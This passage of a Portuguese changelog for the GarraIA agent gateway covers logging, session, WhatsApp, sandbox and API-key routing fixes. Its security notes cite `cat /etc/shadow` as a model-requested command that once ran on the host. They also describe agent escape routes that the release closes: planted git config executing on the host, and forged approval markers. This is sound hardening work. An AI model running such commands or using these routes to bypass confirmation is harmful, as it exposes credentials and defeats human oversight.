  `install.ps1` nao tinha a falha (`[Console]::IsInputRedirected` consulta
  `GetConsoleMode`, nao permissao); a suite dele ganhou os casos espelhados
  que rodam a sonda real em processos filhos.
- **`GET /admin/api/logs` passa a ler so a cauda do `garraia.log` e deixa de
  responder 500 com byte que nao e UTF-8 (#1371).** O handler fazia
  `read_to_string` do arquivo inteiro a cada requisicao para devolver as
  ultimas `limit` linhas. Com o log do daemon crescendo entre restarts, isso
  custava memoria e CPU proporcionais a toda a historia do daemon, e a
  escrita crua que chega pelo descritor herdado (panic, filho com stderr
  herdado) nao tem garantia de ser UTF-8, o que derrubava a leitura inteira.
  Agora o `/admin/api/logs` usa a mesma leitura do `GET /api/logs`: no
  maximo 512 KiB do fim do arquivo, com teto que vale mesmo se o daemon
  escrever durante a leitura, em UTF-8 lossy (o byte invalido vira U+FFFD),
  e sem a linha partida pelo corte.
- **`garraia status | head` deixa de terminar em panico (#1371).** O
  runtime do Rust ignora SIGPIPE, entao um `println!` num pipe cujo leitor
  ja fechou recebia `EPIPE` e o processo morria com "failed printing to
  stdout: Broken pipe" e exit 101 (ou, no `garraia logs`, com "Error: Broken
  pipe" e exit 1). Nos comandos que so leem e imprimem, o SIGPIPE volta ao
  padrao do Unix antes da primeira escrita: o comando sai em silencio no
  primeiro `write` sem leitor, como `ls | head`, e o shell ve 141. Entram
  `status`, `about`, `logs` (inclusive `--follow`), `doctor`, `runs list`,
  `config check`, `memory stats|list|search`, `mcp list`, `channel list|status`,
  `skill list`, `glob`, `whatsapp status`, `ask` e
  `desktop --status|--no-launch`. O gateway (`start`, `restart`, o daemon),
  o `mcp-server` e o REPL do `chat` ficam com o sinal ignorado, porque la um
  leitor que some tem de virar erro tratado e nunca a morte do processo, e o
  mesmo vale para os comandos que mudam estado. A decisao e um `match`
  exaustivo ate o subcomando aninhado, sem curinga: um subcomando novo, de
  primeiro nivel ou aninhado (um `memory` ou `config` novo, por exemplo), nao
  compila sem alguem decidir de que lado ele fica, e um teste varre o corpo
  da funcao para que ninguem troque isso por `matches!` ou `_ =>`. No
  Windows nada muda.
- **`garraia start -d` deixa de apagar o `garraia.log` a cada start e de
  rasgar a cabeca dele (#1371).** O daemon abria o log com `File::create`,
  que trunca, e sem `O_APPEND`. Com isso cada start do daemon apagava o log
  da execucao anterior, justo o que se quer ler ao reiniciar depois de uma
  queda. E esse descritor vira stdout e stderr do daemon pelo `dup2`, entao
  tudo que escrevia cru nele (a mensagem de um panic, um `eprintln!`, um
  filho com o stderr herdado) caia no offset proprio do descritor, que
  comeca em 0, por cima das linhas que o `tracing` ja tinha gravado: o smoke
  de instalacao limpa da v0.4.4 achou "Secure MCP Filesystem Server running
  on stdio" na primeira linha, seguido de meia linha de tracing. O log agora
  abre em append: cada escrita vai para o fim do arquivo, atomicamente, e as
  execucoes anteriores ficam. O arquivo cresce sem rotacao, como ja crescia
  no `garraia start` em foreground, que sempre abriu o mesmo arquivo em
  append.
- **Sessao REST sobrevive ao restart do gateway: `GET /api/sessions/{id}/history`, `POST .../messages` e `DELETE /api/sessions/{id}` deixam de responder 404 para sessao que esta no `sessions.db` (#1372).**
  Os tres handlers so olhavam o mapa em memoria, que nasce vazio a cada
  subida, e davam `{"error":"session not found"}` antes da hidratacao que
  carregaria as mensagens do disco (achado do smoke de instalacao limpa da
  v0.4.4, em todos os cenarios). Agora a sessao fora da memoria volta do
  banco, o historico e servido e o turno novo grava ao lado dos antigos; o
  `DELETE` volta a revogar os tokens depois de um restart. So volta a sessao
  que so a superficie REST gravou: canal da linha `api` no tenant `default`,
  nenhuma chave do Chat Sync, tokens so de `api` e o canal de cada mensagem
  so `api`. Sessao de Telegram, WhatsApp, web, mobile ou do `garraia chat
  --persist` segue 404 por esta rota ate a propria superficie a trazer de
  volta, e nada dela e reescrito (o `--resume latest` do CLI continua achando
  a sua). Id que nao existe segue 404 sem criar linha, e banco ilegivel da
  500 sem readotar nada. O gate de `api_key` e o `origin_guard` rodam antes
  do handler e nao mudam. O `working_dir` da sessao continua so em memoria:
  depois do restart a sessao REST volta sem ele.
  Sessao encerrada pelo `DELETE` nao volta: revogar os tokens so esvaziava
  `session_tokens`, e a linha de uma sessao encerrada ficava igual a de uma
  viva. O `DELETE` agora grava `api_logout` no metadado da linha (so o
  metadado; tenant, canal e usuario ficam) e a readocao recusa quem a
  carrega com o mesmo 404 de id desconhecido, como era antes desta mudanca
  depois do TTL ou do restart. Se a marca nao pode ser gravada, o `DELETE`
  responde 500 `failed to record logout` em vez de `ok`, com os tokens ja
  revogados. E `POST /api/mode/select` deixa de reescrever tenant, canal e
  usuario da linha que ja existe: o upsert com o `X-Session-Id` de qualquer
  id reetiquetava a sessao de outra superficie (uma `whatsapp-<numero>` ainda
  sem mensagem, por exemplo) como da API, e a readocao passava a aceita-la.
  Agora ele so cria a linha que falta e grava apenas o modo.
  Limite conhecido: a marca so existe para `DELETE` feito a partir desta
  versao. Uma sessao REST encerrada numa versao anterior ficou sem ela, e
  depois da atualizacao volta a ser lida por esta rota como uma sessao viva.
  A rota e do proprio operador (loopback, ou o gate de `api_key` num bind
  exposto) e o historico ja esta no `sessions.db` dele; quem quiser apagar
  de vez faz um novo `DELETE`, que agora grava a marca.
- **O pedido de confirmacao chega ao usuario sem o marcador interno (#1373).**
  Quando um comando de risco pausava o turno, o texto da ferramenta subia
  inteiro como resposta, e o usuario do WhatsApp (e de todo canal e do web
  chat) recebia `[CONFIRM_REQUIRED:6b2e7f7e9f135cbc] O comando a seguir requer
  confirmacao...`. O marcador sai no unico ponto em que o pedido vira texto do
  humano, o despacho de ferramenta do runtime, que alimenta as quatro copias do
  loop e o `tool_program` - e sai tambem da linha da ferramenta nos sinks de
  eventos (o resumo e a saida do `tool_finished` que a `garraia chat` desenha e
  que o `/ws` envia), que o mesmo despacho mandava antes da pausa com o
  conteudo cru. A frase que fica continua dizendo o comando e "Responda
  **sim** para executar". A aprovacao nao muda: a impressao digital segue no
  `ToolResult` do historico e no registro de pedidos pendentes, e digitar o
  marcador nunca aprovou nada.
- **O log do WhatsApp vinculado mostra o final certo do numero conectado
  (#1373).** `Jid::last4` contava todos os digitos do JID, inclusive o sufixo
  de aparelho: `5511555554321:7@s.whatsapp.net` virava `phone_last4=3217`, o
  final de um numero que nao existe, justamente na linha em que o operador
  confere qual conta conectou. Agora so a parte de usuario conta (antes do `:`
  e do `@`), o mesmo corte do `phoneLast4` da ponte, para JID de telefone,
  `@lid`, grupo e JID sem dominio.
- **O gateway sobe a ponte do WhatsApp vinculado deste binario, e nao a da
  versao anterior (#1373).** So o `garraia whatsapp link` materializava o
  `bridge.mjs`, o `package.json` e o `package-lock.json` embutidos; depois de
  um `garraia update` o gateway seguia lancando o `bridge.mjs` que estava no
  disco (o da 0.4.4 nao tem o conserto do `@lid`) ate alguem vincular de novo.
  Agora o supervisor do canal regrava, antes de lancar a ponte, so os arquivos
  que diferem do embutido (diretorio `0700` e allowlist de nome mantidos, I/O
  em `spawn_blocking`), e roda o `npm ci` so quando falta `node_modules` ou
  quando nada prova que a arvore e a do lock embutido. Provam o carimbo
  `.garraia-deps-sha256` (gravado quando o `npm ci` do GarraIA sai 0, e posto
  em `pending` antes de um manifesto ser reescrito e antes de cada `npm ci`) ou
  o registro do proprio npm, `node_modules/.package-lock.json`, quando lista
  exatamente os pacotes do lock embutido e nao e mais velho que a arvore - o
  que adota sem `npm` uma instalacao da 0.4.4 cujo `npm ci` terminou (e nao
  mais uma pela metade) e o `npm ci` que o usuario roda a mao. Se o `npm` do
  gateway falhar, a ponte nao sobe e a arvore que ele deixou pela metade sai do
  disco; sem `npm` na PATH do gateway, a ponte nao sobe e nada e apagado. Nos
  dois casos o `/api/diagnostics` e o `garraia whatsapp status` mostram "sem
  dependencias" com o passo `rode npm ci em <dir> e reinicie o gateway`, que
  agora funciona: o boot seguinte adota a arvore. A sessao vinculada nao e
  tocada. O `garraia whatsapp link` usa a mesma regra, e ja nao roda `npm` so
  porque o `bridge.mjs` mudou.
- **O job de cobertura do CI deixa de ser cancelado por tempo (#1377).** Ele levava
  de 21 a 24 minutos ate a v0.4.4, e com os testes da v0.4.5 passou do teto
  de 30: em `main`, depois do trem da onda B, saiu cancelado com todos os
  testes verdes e o relatorio ja gerado. O teto sobe para 45 minutos, que
  continua pegando um teste travado.

### Security
- **`agent.sandbox` passa a conter `run_tests`, `git_diff`, `code_review` e `repo_search` (#1225).**
  Ate aqui so o `bash` consultava a policy: com `mode: all` essas quatro tools
  continuavam spawnando no host. Agora elas passam por um spawn que monta o
  argv do `docker run`/`podman run` sem shell nenhum (argumento hostil do
  modelo chega literal ao programa), com as mesmas recusas fail-closed do
  `bash` (sem backend, binario ausente, fora de unix, imagem com `-`, mount
  invalido) e mais uma: `backend: ssh` e recusado para elas, porque o host
  remoto nao tem o diretorio de trabalho. No timeout o container e removido
  (`rm -f garra-sbx-<uuid>`), e o `bash` sandboxado passa a fazer o mesmo
  (antes o container dele seguia rodando depois do timeout, com o workdir
  montado rw). O `working_dir` que o modelo passa ao `run_tests` fica no jail
  das file tools antes de virar o mount do container, e no gateway o
  `run_tests` so existe em `standard` quando o sandbox docker/podman o cobre
  (#1272). O `ssh` + container remoto fica como won't-do:
  `backend: docker` com um `docker context` `ssh://` ja entrega isso.
- **TLS configurado pela metade recusa o boot em vez de servir HTTP puro (#1247).**
  Com so `gateway.tls_cert_path` ou so `gateway.tls_key_path` no arquivo, o
  gateway caia em `serve_plain` sem aviso: o operador pediu TLS e recebia
  texto claro, credencial de gateway inclusive. Agora `garraia start`,
  `restart` e `start -d` saem com exit 78 (`EX_CONFIG`) nomeando o campo que
  falta, antes de ligar o socket e antes do fork. Escotilha consciente:
  `GARRAIA_ALLOW_INVALID_CONFIG=1` (exatamente `1`), que sobe e continua
  logando o achado como erro. Quem embute o `GatewayServer` sem a CLI recebe
  um `warn!` nomeando o campo ausente no ponto de uso.
- **`garraia start` recusa subir num bind exposto sem credencial de gateway (#1261).**
  **Quebra de compatibilidade para deploys expostos sem chave:** `start`,
  `start -d` e `restart` saem com exit 78 (`EX_CONFIG`) quando qualquer
  endereco resolvido do bind nao e loopback e nao ha `gateway.api_key` nem
  `GARRAIA_GATEWAY_API_KEY`. Antes o boot so avisava e subia com o `/ws` (tools
  de arquivo e de dispositivo) e o `/api/mcp/marketplace/install` abertos para
  quem alcancasse a porta. A recusa vem antes do bind, antes do fork em `-d`
  (a mensagem chega ao terminal) e antes de o `restart` derrubar o daemon
  atual; TLS nao isenta, e um nome que nao resolve tambem e recusado. A
  mensagem diz como corrigir usando o binario instalado: `garraia init`,
  `gateway.api_key`, `GARRAIA_GATEWAY_API_KEY` ou `--host 127.0.0.1`. Deploy
  aberto de proposito atras de proxy que autentica tem o opt-out
  `gateway.allow_unauthenticated_network_bind: true`, so no arquivo (sem env
  nem flag, para que a mesma injecao de `HOST` que expoe o bind nao desligue
  a guarda), com aviso alto em todo boot. **Migracao (faca ANTES de subir a
  imagem v0.4.5, `latest` incluso):** a imagem Docker, os tres
  `docker-compose*.yml` (o `.env.example` traz a linha vazia, para preencher) e os pods RunPod
  precisam de `GARRAIA_GATEWAY_API_KEY` no ambiente (`openssl rand -hex 32`);
  sem ela o container sai com 78 e o `restart: unless-stopped` o reinicia em
  loop. O chart Helm ganhou `gatewayApiKey` (Secret proprio, gerado no install
  e preservado no upgrade, ou `existingSecret`/`value`; `helm template`/ArgoCD
  precisam de um dos dois) e recusa renderizar a chave via `secretEnv`. O
  modulo Terraform/ECS ganhou a variavel **obrigatoria**
  `gateway_api_key_secret_arn` (Secrets Manager ou SSM), injetada como
  `GARRAIA_GATEWAY_API_KEY`, e a role de execucao passou a ler os ARNs de
  `secrets` — um `terraform plan` sem ela falha antes de trocar a imagem.
  Instalacoes do `install.sh` e a unit systemd ligam em loopback e nao mudam.
  O desktop, o cookie de sessao (`Secure`), o alerta do admin e o hot-reload
  do `config.yml` passam a enxergar a chave que so vem da env. Nova env `GARRAIA_GATEWAY_API_KEY`:
  vence o arquivo, vazia conta como ausente, e mora num campo que o serde
  nunca le nem grava, entao um `save()` depois do `load()` nao a escreve no
  `config.yml`. `garraia config check` passa a dizer **Error** onde o `start`
  recusaria, e reporta a env so por presenca.
- **O `bash` do `garraia mcp-server` e do gateway deixa de rodar no host em `standard` (#1272).**
  Em `execution.profile = standard` a tool `bash` so e registrada quando
  `agent.sandbox` a coloca dentro de um container `docker` ou `podman` que
  existe no host (todo comando passa por `wrap_command`, sem fallback para o
  host); em `execution.profile = isolated-pod` explicito ela roda no host do
  pod, com a denylist e o tier arriscado ligados. Em qualquer outro caso
  (sandbox desligado, o default; `ssh`, que e execucao remota; `bash` em
  `elevated`; `allowlist` sem `bash`; binario ausente) ela simplesmente nao
  existe: antes, um `cat /etc/shadow` ou um `echo x > /qualquer/lugar` pedido
  pelo modelo rodava no host, porque o tier arriscado so pega o que parece
  perigoso. A decisao nunca vem de detectar container. Instalacoes existentes
  continuam subindo: o boot do gateway e do `garraia mcp-server` avisa uma vez
  com `warn!` dizendo por que e como religar, `/api/diagnostics` ganha o check
  `tools.bash`, e o system prompt do `garra_agent` diz ao modelo que nao ha
  shell. `garraia chat` (humano no terminal, com confirmacao) nao muda.
  A regra vale para toda tool que executa codigo do repositorio: o
  `run_tests` do gateway (que roda o `scripts.test` do `package.json`, o
  `build.rs` e o `conftest.py` que o `file_write` consegue escrever) tambem
  nao e registrado em `standard` sem sandbox. Em `isolated-pod` com sandbox
  exigido e inutilizavel a tool fica de fora, em vez de ser anunciada como
  rodando no host do pod.
- **O container do sandbox passa a ser fronteira de verdade (#1272).** `docker
  run` ganha `--cap-drop ALL`, `--pids-limit 512` e `--user <uid>:<gid>` do
  operador (`podman` usa `--userns=keep-id`), entao nada que o comando deixa
  no diretorio montado pertence a root nem e device. O mount e o caminho
  canonico e absoluto do diretorio de trabalho da sessao; relativo,
  inexistente, com `:`, ausente (sessao sem `working_dir`: o cwd do processo
  nunca e montado no lugar), `/`, o `$HOME` ou um ancestral dele agora e
  recusa fail-closed, em vez de rodar sem o mount ou com o disco inteiro.
- **`git_diff` e `code_review` nao executam programa plantado no repositorio
  (#1272).** O git dessas tools roda com `core.fsmonitor=false`,
  `safe.bareRepository=explicit`, `core.hooksPath=/dev/null`, `--no-textconv`,
  todo `filter.<driver>` da config anulado, nenhuma descida em submodulo
  (`--ignore-submodules=all`, `diff.submodule=short`,
  `submodule.recurse=false`: um submodulo tem config propria) e
  `GIT_CONFIG_NOSYSTEM=1`; e
  `file_write` recusa qualquer caminho com componente `.git`, para o modelo
  nao plantar a config que o proximo diff executaria no host.
- **O log deixa de gravar o telefone de quem fala com o GarraIA pelo WhatsApp
  ou pelo Signal (#1343).** O id de sessao desses canais embute o remetente
  (`whatsapp-<telefone>`, `signal-<telefone>`, `whatsapp-linked-<jid>`), e os
  spans do `AgentRuntime` gravam `session_id` em todo evento do turno: o
  canal `whatsapp_linked` ja so logava os 4 ultimos digitos por conta
  propria, mas o span passava o numero inteiro por baixo. O `RedactingWriter`
  do stderr e do `garraia.log` agora troca toda sequencia de 10 ou mais
  digitos que nao esteja colada a letra por `…` e os 4 ultimos; hash
  hexadecimal e UUID passam intactos. O `Debug` do escopo de aprovacao
  mascara a sessao do mesmo jeito, e o do registro de pedidos pausados mostra
  so quantos ha. O `user_id` do LINE, que nao e numerico, continua legivel.
- **A chave de um provider so vai para o endpoint da propria entrada `llm:` (#1370).**
  `garraia ask -p openai` (e o `garra_ask`/`garra_agent` do MCP com
  `provider=openai`) lia `llm.openai.api_key` e descartava `llm.openai.base_url`:
  a chave de um endpoint OpenAI-compativel proprio era enviada para
  `https://api.openai.com`. O smoke de instalacao limpa da v0.4.4 pegou isso, e a
  auditoria dos outros pontos de construcao da CLI achou a mesma classe de
  defeito em mais quatro lugares: `-p anthropic` e `-p openrouter` tambem
  ignoravam a `base_url`; a autodeteccao (sem `agent.default_provider`) fazia o
  mesmo com os tres; o caminho do `agent.default_provider` lia a `base_url` da
  entrada padrao mas a chave de `llm.<tipo>` (com `default_provider: lmstudio` e
  um `llm.openai` ao lado, a chave do `llm.openai` ia para o LM Studio) e largava
  a `base_url` de um default `anthropic`; e o `--url` avulso mandava
  `OPENAI_API_KEY` ou `GARRAIA_EMBEDDING_API_KEY` para o endereco digitado.
  Agora endpoint e credencial saem sempre da mesma entrada
  (`crates/garraia-cli/src/provider_binding.rs`): dentro dela o `api_key` vence a
  variavel de ambiente do tipo; sem entrada, o endpoint e o padrao do tipo e a
  chave so vem do ambiente, nunca de outra entrada; o `--url` usa `LLM_API_KEY`
  ou a chave da entrada com a mesma `base_url`. **A variavel de ambiente do tipo
  (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `OPENROUTER_API_KEY`, inclusive a de um
  `.env` do diretorio corrente) so vai para o host padrao do tipo:** ela preenche
  uma entrada sem `api_key` apenas quando a entrada nao tem `base_url` ou tem o
  proprio host padrao (o `https://openrouter.ai/api/v1` que o `garraia init`
  grava continua funcionando com a chave na env). **Mudanca de comportamento:**
  uma entrada com `base_url` propria e sem `api_key` deixa de receber a variavel
  do ambiente, inclusive pelo `agent.default_provider` (onde ela ja era enviada
  para a `base_url` antes desta versao); o OpenAI-compativel manda o marcador
  `not-needed`, e `anthropic`/`openrouter` recusam com erro. Quem dependia disso
  poe o `api_key` na propria entrada. `-p <alias>` (uma entrada `llm:` com outro
  nome, ja aceita pela policy do MCP) passa a funcionar em vez de falhar com
  "Provider desconhecido", e o `garra_agent` resolve o provider pelo id com que
  ele foi registrado, entao um alias de `anthropic`/`ollama`/`llamacpp` (e o
  proprio `llamacpp`) nao falha mais com "provider '<nome>' not found". Na
  autodeteccao, um `llm.openrouter` que declara `provider: openai` com chave
  propria volta a ser escolhido, vinculado inteiro (a chave dele vai para a
  `base_url` dele); sem chave propria, o candidato cai para a
  `OPENROUTER_API_KEY` do ambiente no host padrao, em vez de sumir.

## [0.4.4] - 2026-09-21

Release que faz o WhatsApp pessoal funcionar numa instalacao nova e da ao
operador de pod um jeito explicito de entregar poder total ao agente. Na v0.4.3
o canal `whatsapp_linked` recusava subir sempre que existisse qualquer
ferramenta MCP registrada — e toda instalacao nova ganha o servidor
`filesystem` no primeiro boot —, entao "instalar + `garra whatsapp link`" nunca
chegava a responder. A recusa, obsoleta desde a #1288, saiu (#1327): o piso
`search` do canal continua negando ferramenta MCP por nome a cada turno, contra
o inventario vivo. Os instaladores passam a criar o alias `garra` ao lado de
`garraia` (#1328), e toda instrucao do fluxo do WhatsApp nomeia o executavel que
esta rodando, nunca um binario que nao existe na maquina.

O centro da release e o ADR 0024: perfis de execucao `standard` e
`isolated-pod`, com a regra "poder total dentro do pod isolado; nenhum acesso
implicito fora do pod". `standard` e o de sempre e continua o default.
`isolated-pod` so liga por escolha do operador — `execution.profile` no
`config.yml` ou `GARRAIA_EXECUTION_PROFILE`, nunca por deteccao de container —,
avisa no boot o que libera e o que NAO isola, e aparece no `config check`, no
`/api/diagnostics`, no `/api/settings/effective` e no `garraia whatsapp status`.
Dentro dele o dono declarado do WhatsApp (`channels.whatsapp_linked.owners`),
em conversa 1:1, ganha o piso `code` — `bash`, `file_write`, subagentes e toda
ferramenta MCP —, enquanto contato so pareado, admitido que nao e dono e
qualquer grupo continuam no piso de `standard`. O MCP `filesystem`
autoprovisionado deixa de nascer em `$HOME` nos dois perfis: vai para
`agent.file_roots` ou `<data_dir>/workspace` em `standard` e para
`execution.pod_root` em `isolated-pod`, e o diagnostico aponta a raiz antiga de
instalacoes anteriores. O gate de comando arriscado do `bash`, o jail das file
tools e o sandbox continuam ligados nos dois: o perfil libera ferramentas, nao
desliga protecoes. A implementacao passou por auditoria de seguranca R4 e por
revisao adversarial em quatro lentes, com todos os achados corrigidos antes do
merge.

Tambem entra o `tool_program` intrinseco do `AgentRuntime` (#1226 S-B): o modelo
manda um programa de ate 16 passos e o runtime executa sem voltar ao LLM entre
eles, com cada passo pelo mesmo despacho, o mesmo `ToolGate`, o mesmo orcamento
e a mesma pausa de confirmacao do loop normal. A revisao pos-merge fechou onze
achados antes da release — entre eles, variavel `$nome` nao resolvida agora
falha o passo em vez de chegar a ferramenta como texto, a pausa para
confirmacao devolve ao modelo o que os passos anteriores ja fizeram, e um
programa de um passo so nao escapa mais do detector de loop. Na mesma rodada a
aprovacao de comando (GAR-187) passou a valer so para o pedido que pausou o
turno (#1339): saida comum de tool, recusa do gate e resposta do provider nao
carregam mais marcador de confirmacao aprovavel. O `config check`
passa a julgar o bind pelo que o `garra start` de fato usa (env, senao o
default do clap `127.0.0.1:3888`) e a apontar `gateway.host`/`gateway.port`
do arquivo como chaves que o start nao le (#1261, cujas decisoes de
comportamento seguem com o dono). Na infraestrutura, o Security Gate deixou de
cair no timeout depois de os testes passarem (#1332), a imagem Docker volta a
construir com o bridge do WhatsApp, o AppImage aarch64 da release volta a ser
empacotado e o aviso de atualizacao deixou de anunciar versao mais velha.

### Added
- **`tool_program` intrinseco no `AgentRuntime`, com gate por passo (#1226 S-B).**
  O modelo pode encadear ate 16 chamadas de ferramenta num unico turno, sem
  voltar para o LLM entre passos — mas nao e um caminho paralelo: cada passo
  resolve pelo mesmo `find_tool` e passa pelo mesmo `dispatch_tool_call` do
  loop normal (recursivo, ainda um unico ponto de consulta ao `ToolGate` no
  fonte), entao um programa nunca alcanca ferramenta que o modo negaria fora
  dele, nem pula o orcamento por passo, a deteccao de loop ou os eventos de
  tool — validado table-driven contra os nove perfis nativos. Passo negado
  pelo gate, passo que falha, ou o orcamento do turno se esgotando no meio
  (com a tarefa ainda com folga — o mesmo caso em que o loop normal so
  reseta o contador) encerram o programa ali, com os passos ja executados
  no relatorio; so a tarefa esgotando de verdade, ou um loop de passos
  identicos, abortam a conversa. `tool_program` chamando `tool_program` e
  recusado (sem aninhamento). `"$var"` encadeia a saida de um passo para o
  proximo, mas so quando ela e um numero inteiro — substituicao vira
  `Number`, nunca texto bruto, ao contrario do prototipo `ToolRegistry::
  execute_program` (`garraia-tools`, `#[deprecated]` desde a #1226 S-E) que
  reusava qualquer string na integra. Um passo que pede confirmacao humana
  pausa o programa e devolve so o prompt daquele passo ao usuario (nunca a
  saida dos passos anteriores, que ficaria colada ao pedido de aprovacao).
  Teto agregado de 120s, checado a cada passo (sobrevive ao estouro com o
  relatorio parcial intacto), alem do timeout por passo, contra um perfil
  com `GARRA_TOOL_TIMEOUT_SECS` generoso.
- **Perfil de execucao e raiz do MCP `filesystem` visiveis no console (ADR
  0024, #1329).** `GET /api/diagnostics` ganha duas linhas: `execution.profile`
  (`ok` em `standard` com a fonte; `warning` permanente em `isolated-pod`
  dizendo a fonte, o piso do WhatsApp pessoal, a CONTAGEM de `owners` — nunca
  as identidades — e a raiz do MCP, com o passo de reversao pelos dois
  caminhos) e `mcp.filesystem_root` (`skipped` sem servidor `filesystem`;
  em `standard`, `warning` nomeando a primeira raiz persistida fora de
  `agent.file_roots` / `<data_dir>/workspace`, comparada canonicamente
  quando os diretorios existem; `ok` em `isolated-pod`, onde o pod e a
  fronteira). `GET /api/settings/{schema,effective}` ganha as linhas
  read-only `security.execution_profile` (`standard` | `isolated-pod`, com a
  origem real `default` | `file` | `env`) e `security.execution_pod_root`.
- **Perfil de execucao `standard` | `isolated-pod` (ADR 0024, #1329) — secao
  `execution` e politica de boot.** Nova secao `execution` em `config.yml`
  (`profile: standard | isolated-pod`, `pod_root` opcional) e a env
  `GARRAIA_EXECUTION_PROFILE`, que vence o arquivo e e resolvida uma vez pelo
  `ConfigLoader` com a origem registrada (`default` | `file` | `env`). Secao
  ausente = `standard` = comportamento de hoje. Valor invalido (arquivo ou
  env) e erro de carga: o gateway nao sobe, e `garra config check` reporta
  `Error` em `execution.profile` (exit 2) em vez de cair em `standard` em
  silencio. A env nunca e promovida ao arquivo por um `save`. O `config check`
  mostra perfil e origem no sumario e avisa quando `execution.pod_root` esta
  em `standard` ou e relativo, e quando `channels.whatsapp_linked.owners`
  esta preenchido fora de `isolated-pod` (so a contagem, nunca as
  identidades). O gateway ganha `bootstrap::execution` — politica pura com a
  raiz do MCP `filesystem` por perfil (`agent.file_roots` ou
  `<data_dir>/workspace` em `standard`; `execution.pod_root` ou o mesmo
  workspace em `isolated-pod`; **nunca** `$HOME`) e o anuncio de boot
  (`info!` em `standard`; `warn!` unico em `isolated-pod` dizendo o que foi
  liberado, o que o perfil NAO isola e como reverter). Nenhum codigo le
  marcador de container para decidir o perfil; dois testes varrem o fonte e
  proibem esses literais.
- **Perfil de execucao isolated-pod: poder total dentro do pod, nada implicito
  fora (#1329, ADR 0024).** O Garra passa a ter dois perfis de execucao.
  `standard` (default, secao ausente) e a postura de hoje para maquina
  compartilhada. `isolated-pod` e a declaracao explicita do operador de que o
  processo roda num pod/container descartavel — e o pod, nao o Garra, e a
  fronteira de seguranca. Liga-se por `execution.profile: isolated-pod` no
  `config.yml` ou pela env `GARRAIA_EXECUTION_PROFILE`, que vence o arquivo e
  nunca e gravada nele; valor invalido recusa o boot em vez de cair em
  `standard` em silencio. Nenhum codigo le `/.dockerenv`, cgroup ou env de
  runtime de container para decidir o perfil — testes varrem o fonte.
  No WhatsApp pessoal, a nova chave `channels.whatsapp_linked.owners`
  (mesma normalizacao de `allow`) declara o dono: em `isolated-pod`, e so em
  conversa 1:1, ele recebe o piso `code` (`bash`, `file_write`, subagentes e
  toda tool MCP) em vez de `search`; grupo, contato so pareado e identidade
  desconhecida continuam no piso `standard`, e `owners` fora de
  `isolated-pod` e apenas um `Warning` no `config check`. O MCP `filesystem`
  autoprovisionado deixa de nascer em `$HOME` em qualquer perfil: em
  `standard` usa `agent.file_roots` ou `<data_dir>/workspace`; em
  `isolated-pod` usa `execution.pod_root` ou o mesmo workspace; um `mcp.json`
  anterior nunca e reescrito, e o diagnostico avisa quando ele ainda aponta
  para fora das raizes declaradas. O jail das file tools nativas, o gate de comando
  arriscado do `bash` e `agent.sandbox` continuam ligados: o perfil libera
  ferramentas, nao desliga protecoes. Observabilidade: `WARN` unico no boot
  em `isolated-pod` (o que foi liberado, o que o perfil NAO isola, como
  reverter); checks `execution.profile` e `mcp.filesystem_root` em
  `/api/diagnostics`; linha read-only `security.execution_profile` em
  `/api/settings/effective`; perfil, piso do dono e contagem de donos em
  `garra whatsapp status`; perfil e origem no sumario do `config check`;
  cada turno do WhatsApp loga `phone_last4` + perfil + piso. A instrucao
  pos-link do `garra whatsapp` usa o nome do executavel em execucao
  (`garraia` ou `garra`). Guia: `docs/execution-profiles.md`.

### Changed
- **A doc do sandbox por tool nao insinua mais que OpenShell/Crabbox estao
  chegando (#1225).** O comentario de modulo de `garraia-agents::sandbox`
  remetia a fatia S6 a issue de tracking como assunto em aberto, o que lia
  como entrega pendente. O texto agora nomeia os tres backends que existem
  de fato (`Docker`, `Podman`, `Ssh`) e deixa claro que fechar OpenShell e
  Crabbox como won't-do e a recomendacao registrada em #1225 — a decisao
  final continua sendo do dono. Tambem corrige a descricao de
  `backend: None`: com sandbox obrigatorio, o comando e recusado
  fail-closed, nao roda no host como um quarto modo implicito. Mudanca so
  de documentacao, sem efeito em comportamento.

### Fixed
- **`tool_program` fecha os achados da revisao pos-merge (#1226).** O
  envelope continua contando no orcamento, mas saiu da janela de deteccao de
  loop: repetir o mesmo passo em programas de um passo so, volta apos volta,
  alternava a janela entre `tool_program` e o passo e o corte de 3 chamadas
  identicas nunca vinha (sobrava so o teto da tarefa, ~25 repeticoes). Um
  `"$nome"` sem valor agora falha o passo antes do despacho, com
  `parou_no_passo` e o nome da variavel, em vez de chegar a ferramenta como o
  texto `"$nome"` (que o `bash` expandiria como variavel de ambiente); e um
  passo com `as` cuja saida nao e inteiro falha ali, em vez de sair
  `"ok": true` sem criar a variavel. Na pausa por confirmacao humana, o
  `ToolResult` do modelo passa a levar o relatorio parcial (passos ja
  executados, `parou_no_passo`, `vars`) depois do pedido, e o texto do humano
  continua so com o pedido do passo; o primeiro marcador do conteudo e sempre
  o do pedido. Um passo negado pelo gate fecha o proprio `tool_started` com um
  `tool_finished` (antes ficava aberto dentro do par do programa). Testes
  novos cobrem o modo `ask` nativo com a lista `denied`, quais perfis nativos
  expoem `tool_program`, a retomada apos aprovacao e o equilibrio dos eventos
  no streaming; `docs/src/modes.md` e o threat model documentam a superficie.
  Na revisao de seguranca do proprio conserto, dois ajustes: um programa
  que para antes de despachar qualquer passo (mal formado, mais de 16
  passos, `$var` indefinida no passo 0) volta a cair no detector de loop na
  terceira repeticao, e o relatorio parcial de uma pausa neutraliza qualquer
  `[CONFIRM_REQUIRED:` vindo de saida de passo, entao a aprovacao nao
  depende mais de o marcador verdadeiro vir primeiro.
- **`config check` resolve o bind como o `garra start`: env, senao o default do clap —
  nunca o arquivo (#1261).** A #1325 fazia o achado de exposicao cair em
  `gateway.host`/`gateway.port` do arquivo quando `HOST`/`PORT` nao estavam na env, mas
  o `start` nunca le essas chaves: o arg do clap sempre traz um valor (flag, env ou
  `127.0.0.1:3888`) e o `main.rs` escreve por cima da config carregada. Resultado: um
  `0.0.0.0` no arquivo ainda virava "binds all interfaces" sobre um valor morto, e o
  texto com env dizia que ela "sobrescreve o arquivo" — falso. Agora o veredito de
  exposicao usa env > default do clap (constantes espelhadas de `main.rs`, presas por
  um teste que le aquele fonte), julga qualquer IP fora do loopback como o gateway faz
  (nao so `0.0.0.0`/`::`) e avisa a parte quando um hostname nao da para julgar; as
  chaves do arquivo que diferem do bind efetivo viram um aviso proprio, "not read by
  `garra start`", em vez de fingir exposicao; e a ressalva do achado passa a dizer que
  `garra restart` ignora `HOST`/`PORT`. Sem mudanca de comportamento de boot.
  `docs/auth-config.md` 5.1 descreve o estado pos-#1325 e aponta a #1261 (reaberta)
